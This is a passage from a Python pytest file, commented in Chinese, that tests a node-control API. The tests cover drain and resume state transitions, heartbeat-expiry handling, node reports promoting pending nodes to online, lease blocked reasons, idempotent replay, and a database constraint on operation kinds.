        assert resp.status == 200, resp.raw
        data = resp.data
        assert set(data) == CONTROL_KEYS, data
        assert data["kind"] == "resume"
        # 受理即完成：控制意图已落地，只是目标状态是 pending
        assert data["state"] == "succeeded"
        assert data["control_revision"] == 3
        assert data["scheduling_disabled"] is False
        assert data["drain_operation_id"] is None
        assert data["safe_to_stop"] is False
        reasons = data["blocked_reasons"]
        assert [item["code"] for item in reasons] == ["heartbeat_missing"], reasons
        for item in reasons:
            assert set(item) == {"code", "detail"}, item
            assert item["detail"].strip(), item

        node = await _node_row(dsn, "node-resume-3")
        assert node["status"] == "pending", node
        assert node["scheduling_disabled"] is False, node
        assert node["active_drain_operation_id"] is None, node
        assert int(node["control_revision"]) == 3, node

        # 原因落库（详情读活列，与创建回执一致）
        op = await _fetch_one(
            dsn, "SELECT * FROM dfc_node_operation WHERE id = %s", (data["operation_id"],)
        )
        assert op is not None
        assert op["state"] == "succeeded", op
        assert op["finished_at"] is not None, op
        assert op["drain_operation_id"] == drain_id, op
        assert int(op["expected_control_revision"]) == 2, op
        assert [item["code"] for item in op["blocked_reasons"]] == ["heartbeat_missing"], op
        detail = await api.get(
            f"/nodes/node-resume-3/operations/{data['operation_id']}", token=token
        )
        assert detail.status == 200, detail.raw
        assert detail.data["state"] == "succeeded", detail.data
        assert [
            item["code"] for item in detail.data["blocked_reasons"]
        ] == ["heartbeat_missing"], detail.data

        # 审计照常写（恢复确实被受理）
        audits = await _fetch_all(
            dsn, "SELECT * FROM dfc_audit WHERE action = %s", ("提交节点恢复操作",)
        )
        assert len(audits) == 1, audits

        # pending 不接活：同一执行借不到该节点的配额
        execution_id = f"exec-resume-{uuid.uuid4().hex[:8]}"
        await _seed_execution(dsn, execution_id)
        db = Database(dsn, name="dfc-test-op-resume-pending", min_size=1, max_size=2)
        await db.open()
        try:
            denied = await _reserve_stage(
                db,
                execution_id=execution_id,
                node_ids=["node-resume-3"],
                stage_id="stage_pending",
                slots=1,
            )
            assert denied.ok is False, denied
            assert denied.reason == "node-not-online:node-resume-3", denied.reason
        finally:
            await db.close()

    _run(api_db, monkeypatch, scenario)


def test_resume_expired_heartbeat_parks_node_pending(api_db, monkeypatch):
    """D-177 定稿：心跳已过期 → **200 但只退到 pending**，原因码 `heartbeat_expired`。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-resume-4")
        await _execute(
            dsn,
            "UPDATE dfc_node SET heartbeat_policy = %s::jsonb, heartbeat_at = %s"
            " WHERE id = %s",
            (
                json.dumps(
                    heartbeat.build_policy(
                        revision=1,
                        node_period_seconds=60,
                        task_period_seconds=30,
                        missing_times=3,
                    )
                ),
                timeutil.now() - timedelta(seconds=600),
                "node-resume-4",
            ),
        )
        drained = await _drain(api, token, "node-resume-4", expected=1)
        assert drained.status == 202, drained.raw
        drain_id = drained.data["operation_id"]

        resp = await _resume(
            api, token, "node-resume-4", expected=2, drain_operation_id=drain_id
        )
        assert resp.status == 200, resp.raw
        data = resp.data
        assert set(data) == CONTROL_KEYS, data
        assert data["state"] == "succeeded"
        assert data["control_revision"] == 3
        assert data["scheduling_disabled"] is False
        assert data["drain_operation_id"] is None
        assert [item["code"] for item in data["blocked_reasons"]] == [
            "heartbeat_expired"
        ], data

        node = await _node_row(dsn, "node-resume-4")
        assert node["status"] == "pending", node
        assert node["scheduling_disabled"] is False, node
        assert node["active_drain_operation_id"] is None, node
        assert int(node["control_revision"]) == 3, node

        op = await _fetch_one(
            dsn, "SELECT * FROM dfc_node_operation WHERE id = %s", (data["operation_id"],)
        )
        assert op is not None
        assert op["state"] == "succeeded", op
        assert int(op["expected_control_revision"]) == 2, op
        assert [item["code"] for item in op["blocked_reasons"]] == [
            "heartbeat_expired"
        ], op

    _run(api_db, monkeypatch, scenario)


def test_resume_with_live_heartbeat_succeeds(api_db, monkeypatch):
    """D-177 正常路径：draining + 合法心跳 → 200 置回 online。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-resume-5", heartbeat_at=timeutil.now())
        drained = await _drain(api, token, "node-resume-5", expected=1)
        assert drained.status == 202, drained.raw
        drain_id = drained.data["operation_id"]

        resp = await _resume(
            api, token, "node-resume-5", expected=2, drain_operation_id=drain_id
        )
        assert resp.status == 200, resp.raw
        assert resp.data["control_revision"] == 3, resp.data
        assert resp.data["scheduling_disabled"] is False, resp.data

        node = await _node_row(dsn, "node-resume-5")
        assert node["status"] == "online", node
        assert node["scheduling_disabled"] is False, node
        assert node["active_drain_operation_id"] is None, node
        assert int(node["control_revision"]) == 3, node

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 7b. 端到端：resume 退 pending → 合格上报把节点推回 online
# --------------------------------------------------------------------------- #
def _report_body(
    *,
    boot_id: str = "resume-boot",
    seq: int = 1,
    nonce: str = "resume-nonce-1",
    capacity: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """契约 §9.13 的节点上报体。

    刻意**不含** `environment` 键：环境预检因此视为「未上报」，健康门禁不挡；
    身份由 `dfc_node_identity` 行证明，独立心跳由 `collected_at` 与 `report_seq` 证明。
    """

    body: dict[str, Any] = {
        "report_schema_version": 1,
        "boot_id": boot_id,
        "report_seq": seq,
        "key_id": "",
        "nonce": nonce,
        "collected_at": timeutil.fmt(timeutil.utcnow()),
        "monotonic_elapsed_ms": 1234,
        "components": {"worker_version": "2.0.0"},
        "capacity": (
            capacity if capacity is not None else {"cpu_cores": 8, "mem_total_mb": 16384}
        ),
    }
    return body


async def _seed_identity(dsn: str, node_id: str, principal: str) -> dict[str, Any]:
    """登记一条 Bearer 身份（只存 hash）：`record_report` 的防重放游标挂在真实身份上。"""

    serial = f"serial-{uuid.uuid4().hex}"
    await _execute(
        dsn,
        "INSERT INTO dfc_node_identity (principal, node_id, token_hash, allowed_roles_json,"
        " state, created_by, created_at, issuance_method, issuance_path,"
        " issuance_idempotency_key, issuance_request_sha256, issuance_receipt)"
        " VALUES (%s, %s, %s, %s::jsonb, 'active', %s, now(), 'POST', %s, %s, %s, %s::jsonb)",
        (
            principal,
            node_id,
            f"sha256:{uuid.uuid4().hex}{uuid.uuid4().hex}",
            json.dumps(["node"]),
            await _super_user_id(dsn),
            f"/nodes/{node_id}/identities",
            str(uuid.uuid4()),
            uuid.uuid4().hex + uuid.uuid4().hex,
            json.dumps({"node_id": node_id, "principal_id": principal}),
        ),
    )
    return {"principal": principal, "certificate_serial": serial}


async def _accept_report(
    dsn: str, node_id: str, identity: dict[str, Any], payload: dict[str, Any]
) -> tuple[int, dict[str, Any]]:
    db = Database(dsn, name="dfc-test-op-resume-report", min_size=1, max_size=1)
    await db.open()
    try:
        async with db.transaction() as conn:
            return await coordinator.accept_report(conn, node_id, identity, payload)
    finally:
        await db.close()


def test_parked_pending_node_goes_online_on_first_good_report(api_db, monkeypatch):
    """D-177 端到端：resume 退 pending → 身份+独立心跳+健康齐备的合格上报 → online。

    判据**不放宽**：`pending → online` 仍由 `identity._advance_node_sample` 在
    `metric_quality == good` 的合法上报里完成，`coordinator.accept_report` 只是它的入口。
    """

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-resume-6")
        await _execute(
            dsn,
            "UPDATE dfc_node SET heartbeat_policy = %s::jsonb, heartbeat_at = %s"
            " WHERE id = %s",
            (
                json.dumps(
                    heartbeat.build_policy(
                        revision=1,
                        node_period_seconds=60,
                        task_period_seconds=30,
                        missing_times=3,
                    )
                ),
                timeutil.now() - timedelta(seconds=600),
                "node-resume-6",
            ),
        )
        drained = await _drain(api, token, "node-resume-6", expected=1)
        assert drained.status == 202, drained.raw
        drain_id = drained.data["operation_id"]

        parked = await _resume(
            api, token, "node-resume-6", expected=2, drain_operation_id=drain_id
        )
        assert parked.status == 200, parked.raw
        assert [item["code"] for item in parked.data["blocked_reasons"]] == [
            "heartbeat_expired"
        ], parked.data
        before = await _node_row(dsn, "node-resume-6")
        assert before["status"] == "pending", before

        identity = await _seed_identity(dsn, "node-resume-6", "node-resume-6-principal")
        status, receipt = await _accept_report(
            dsn, "node-resume-6", identity, _report_body()
        )
        assert status == 202, receipt
        assert receipt["accepted"] is True, receipt
        assert receipt["metric_quality"] == "good", receipt

        after = await _node_row(dsn, "node-resume-6")
        assert after["status"] == "online", after
        assert after["heartbeat_at"] is not None, after
        # §9.13.0：普通 reports 永不推进 heartbeat_at 或续租，节点活着由独立心跳通道
        # 证明；合格报告只把 pending→online 并推进 sampling/配额。这里断言「未推进」，
        # 避免把报告当成心跳、让只报指标不跳心跳的节点假活。
        assert after["heartbeat_at"] == before["heartbeat_at"], (
            after["heartbeat_at"],
            before["heartbeat_at"],
        )
        # 上报只推进心跳与配额初始化，不动控制修订（恢复那次的 +1 已经生效）
        assert int(after["control_revision"]) == 3, after
        assert after["scheduling_disabled"] is False, after
        assert after["active_drain_operation_id"] is None, after

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 8. 阻塞原因：真实 lease/unknown 事实
# --------------------------------------------------------------------------- #
def test_drain_reports_outstanding_lease_and_unknown(api_db, monkeypatch):
    """残留租约/未知结果 → `safe_to_stop=false` 且 `blocked_reasons` 列出真实项。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-drain-4")
        await _seed_lease(
            dsn,
            node_id="node-drain-4",
            execution_id="exec-drain-lease",
            reservation_id="res-drain-lease",
            step_id="worker",
            status="leased",
        )
        await _seed_lease(
            dsn,
            node_id="node-drain-4",
            execution_id="exec-drain-lost",
            reservation_id="res-drain-lost",
            step_id="nats",
            status="lost",
        )

        resp = await _drain(api, token, "node-drain-4", expected=1)
        assert resp.status == 202, resp.raw
        data = resp.data
        assert data["safe_to_stop"] is False
        reasons = data["blocked_reasons"]
        assert reasons, "有存量租约时不能给出空原因"
        codes = {item["code"] for item in reasons}
        assert "active_reservation" in codes, codes
        assert "outstanding_lease" in codes, codes
        assert "unknown_outcome" in codes, codes
        assert "auto_start_not_persisted_disabled" in codes, codes
        # 每项都是真实可读的说明，不是占位符
        for item in reasons:
            assert set(item) == {"code", "detail"}, item
            assert item["detail"].strip(), item

        # 不抢占、不释放：租约与预留原样
        steps = await _fetch_all(
            dsn,
            "SELECT step_id, status FROM dfc_exec_step WHERE execution_id = ANY(%s)"
            " ORDER BY step_id",
            (["exec-drain-lease", "exec-drain-lost"],),
        )
        assert [(row["step_id"], row["status"]) for row in steps] == [
            ("nats", "lost"),
            ("worker", "leased"),
        ], steps
        reserved = await _fetch_one(
            dsn,
            "SELECT count(*) AS c FROM dfc_stage_node_reservation"
            " WHERE node_id = %s AND state = 'active'",
            ("node-drain-4",),
        )
        assert int(reserved["c"]) == 2, reserved

        # 详情读活列：与创建回执一致
        detail = await api.get(f"/nodes/node-drain-4/operations/{data['operation_id']}", token=token)
        assert detail.status == 200, detail.raw
        assert detail.data["safe_to_stop"] is False
        assert {item["code"] for item in detail.data["blocked_reasons"]} >= {
            "outstanding_lease",
            "unknown_outcome",
        }

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 9. 进度类：仍是 201，且与控制字段互不影响
# --------------------------------------------------------------------------- #
def test_progress_kinds_201_with_baseline_without_touching_control(api_db, monkeypatch):
    """OS 动作（install/stop/uninstall）受理码 201/202，响应仍是 7 键摘要，控制列不被触碰。

    设计：契约 `:1690-1706`（§9.13.1）把 `kind` 收敛为 install/stop/uninstall/drain/resume
    的闭集，`upgrade` 已取消（迁移 0054）；受理码 install 201、stop/uninstall 202。
    架构 :1460 把「都要求非空 `expected_control_revision`」扩到了全部 kind，所以这里传基线；
    基线只作为受理时的比对依据，**不改**节点控制列。
    """

    async def scenario(api, dsn):
        token = await api.ready_token()

        cases = (
            ("node-progress-1", "install", 201, "awaiting_report"),
            ("node-progress-2", "uninstall", 202, None),
        )
        for node_id, kind, status, state in cases:
            await _seed_node(dsn, node_id)
            # 安装归属在登记时固定（契约 `:1217`，`_seed_node` 已写 `install_dir`），
            # 维护请求体不再带 install_dir（`:1694`）。
            before = await _node_row(dsn, node_id)
            resp = await _register(api, token, node_id, kind=kind, note="控制字段外")
            assert resp.status == status, resp.raw
            assert set(resp.data) == SUMMARY_KEYS, resp.data
            assert resp.data["kind"] == kind
            if state is not None:
                assert resp.data["state"] == state
            node = await _node_row(dsn, node_id)
            assert int(node["control_revision"]) == int(before["control_revision"]) == 1
            assert node["scheduling_disabled"] is False
            assert node["active_drain_operation_id"] is None
            assert node["status"] == "online"

            # 进度操作不写控制列
            op = await _fetch_one(
                dsn,
                "SELECT expected_control_revision, drain_operation_id, control_receipt,"
                " safe_to_stop, blocked_reasons FROM dfc_node_operation WHERE id = %s",
                (resp.data["operation_id"],),
            )
            assert op is not None
            assert int(op["expected_control_revision"]) == 1, op
            assert op["drain_operation_id"] is None, op
            assert op["control_receipt"] is None, op
            assert op["safe_to_stop"] is False, op
            assert op["blocked_reasons"] == [], op

        # 基线缺失 → 400：不再有「OS 动作可以不带基线」的分支
        await _seed_node(dsn, "node-progress-3")
        missing = await _register(
            api, token, "node-progress-3", kind="install", expected_control_revision=None
        )
        assert missing.status == 400, missing.raw
        assert missing.err == "node.operation_invalid", missing.raw

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 10. 控制回执：详情合并 + 同号同内容重放不改控制
# --------------------------------------------------------------------------- #
def test_control_detail_and_replay_keep_receipt(api_db, monkeypatch):
    """详情带控制字段；同 operation_id 同内容重放返回原回执且不动节点控制修订。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-replay-1")

        created = await _drain(api, token, "node-replay-1", expected=1)
        assert created.status == 202, created.raw
        operation_id = created.data["operation_id"]

        detail = await api.get(f"/nodes/node-replay-1/operations/{operation_id}", token=token)
        assert detail.status == 200, detail.raw
        expected_keys = (DETAIL_KEYS | CONTROL_KEYS | {"safe_error_code"}) - {"events_url"}
        assert set(detail.data) == expected_keys, detail.data
        assert detail.data["state"] == "running"
        assert detail.data["control_revision"] == 2
        assert detail.data["scheduling_disabled"] is True
        assert detail.data["drain_operation_id"] == operation_id
        assert detail.data["safe_to_stop"] is False
        assert detail.data["steps"] == []

        # 同号同内容（换一个 Idempotency-Key）→ 原创建回执，不再改控制
        replayed = await _drain(
            api, token, "node-replay-1", expected=1, operation_id=operation_id
        )
        assert replayed.status == 202, replayed.raw
        assert replayed.data == created.data, replayed.data

        node = await _node_row(dsn, "node-replay-1")
        assert int(node["control_revision"]) == 2, node
        assert node["status"] == "draining"
        count = await _fetch_one(
            dsn,
            "SELECT count(*) AS c FROM dfc_node_operation WHERE node_id = %s",
            ("node-replay-1",),
        )
        assert int(count["c"]) == 1, count
        audits = await _fetch_all(
            dsn, "SELECT * FROM dfc_audit WHERE action = %s", ("提交节点排空操作",)
        )
        assert len(audits) == 1, audits

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 迁移 0068（D-192）：kind 闭集收口后的库级生效证据
# --------------------------------------------------------------------------- #
def test_kind_closed_set_blocks_new_historical_kinds(api_db):
    """闭集对**新写入**生效：直插 `deploy` / `upgrade` 被库挡下。

    背景（`0068_node_operation_kind_closure.sql`）：`dfc_node_operation_kind_check`
    **有意**保持 `NOT VALID`（`convalidated=false`）——唯一豁免行是开发库里的历史
    `deploy` 行（所在节点已墓碑 + 已逻辑退役，无 host / 目录 / 制品证据可据实回填）。
    `NOT VALID` 只豁免既有行；本用例证明新增行照样被闭集拒绝，这也是「保留历史行」
    与「收敛闭集」能够同时成立的前提。
    """

    async def _main() -> None:
        node_id = f"node-kind-closed-{uuid.uuid4().hex[:8]}"
        await _seed_node(api_db, node_id)
        actor = await _super_user_id(api_db)

        # 1) 闭集外的历史名字：deploy（0025 时期）/ upgrade（0054 起取消）
        for kind in ("deploy", "upgrade"):
            with pytest.raises(psycopg.errors.CheckViolation) as caught:
                await _execute(
                    api_db,
                    "INSERT INTO dfc_node_operation"
                    " (id, node_id, kind, state, created_by, created_at,"
                    " expected_control_revision)"
                    " VALUES (%s, %s, %s, 'awaiting_report', %s, %s, 1)",
                    (_op_id(), node_id, kind, actor, timeutil.now()),
                )
            assert caught.value.diag.constraint_name == "dfc_node_operation_kind_check", (
                kind,
                caught.value.diag.constraint_name,
            )

        # 2) 两次被拒都没有落行
        left = await _fetch_one(
            api_db,
            "SELECT count(*) AS c FROM dfc_node_operation WHERE node_id = %s",
            (node_id,),
        )
        assert int(left["c"]) == 0, left

        # 3) 约束校验状态：三条安装类约束已收窄并 VALIDATE；kind 检查有意未校验
        rows = {
            row["conname"]: row["convalidated"]
            for row in await _fetch_all(
                api_db,
                "SELECT conname, convalidated FROM pg_constraint"
                " WHERE conrelid = 'dfc_node_operation'::regclass AND contype = 'c'",
            )
        }
        for name in (
            "ck_node_operation_artifact",
            "ck_node_operation_install_dir",
            "ck_node_operation_install_policy",
        ):
            assert rows[name] is True, (name, rows.get(name))
        assert (
            rows["dfc_node_operation_kind_check"] is False
        ), rows["dfc_node_operation_kind_check"]

    support.run(_main)